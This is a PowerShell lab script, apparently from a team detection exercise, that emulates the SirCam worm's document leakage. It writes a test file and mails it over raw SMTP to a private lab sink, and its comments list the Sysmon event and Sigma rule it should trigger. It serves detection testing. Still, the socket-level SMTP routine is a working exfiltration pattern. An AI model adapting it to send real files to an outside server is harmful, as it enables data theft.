# VNVP Team 10 - SAFE emulation of SirCam document leakage over its own SMTP engine (T1048 broad, T1005)
# Benign: writes a synthetic test file and sends it ONLY to the local SMTP sink on the lab Kali VM.
# No address harvesting, no real documents, no external relay.
# Expected trace: Sysmon Event ID 3 (powershell.exe -> 10.165.149.16:25) -> Sigma rules/sigma/rule2.yml
# Kali side: sudo python3 -m aiosmtpd -n -l 10.165.149.16:25

$smtpServer = "10.165.149.16"   # lab Kali VM, host-only network
$port       = 25
$dir        = "C:\Lab"
$file       = Join-Path $dir "secret_doc.txt"

New-Item -ItemType Directory -Path $dir -Force | Out-Null
"Confidential test data" | Out-File $file -Encoding ascii

$client = $null
try {
    $client = New-Object System.Net.Sockets.TcpClient($smtpServer, $port)
    $stream = $client.GetStream()
    $reader = New-Object System.IO.StreamReader($stream)
    $writer = New-Object System.IO.StreamWriter($stream)
    $writer.AutoFlush = $true
    $writer.NewLine = "`r`n"

    function Send-Line($text) { $writer.WriteLine($text); $reader.ReadLine() | Out-Null }

    $reader.ReadLine() | Out-Null          # 220 greeting
    $writer.WriteLine("EHLO lab-test")
    do { $l = $reader.ReadLine() } while ($l -match '^250-')   # read multi-line EHLO reply
    Send-Line "MAIL FROM:<lab-sender@vnvp.test>"
    Send-Line "RCPT TO:<lab-receiver@vnvp.test>"
    Send-Line "DATA"
    $writer.WriteLine("Subject: Stolen doc")
    $writer.WriteLine("")
    $writer.WriteLine((Get-Content $file))
    Send-Line "."
    Send-Line "QUIT"
    Write-Host "[+] Test message sent to the lab sink." -ForegroundColor Green
}
catch {
    Write-Host "[-] Error: $($_.Exception.Message)" -ForegroundColor Red
}
finally {
    if ($client) { $client.Close() }
    Remove-Item $file -ErrorAction SilentlyContinue
    if (Test-Path $file) { Write-Host "[-] Clean-up FAILED" -ForegroundColor Red }
    else { Write-Host "[+] Clean-up verified: test file removed" -ForegroundColor Green }
}
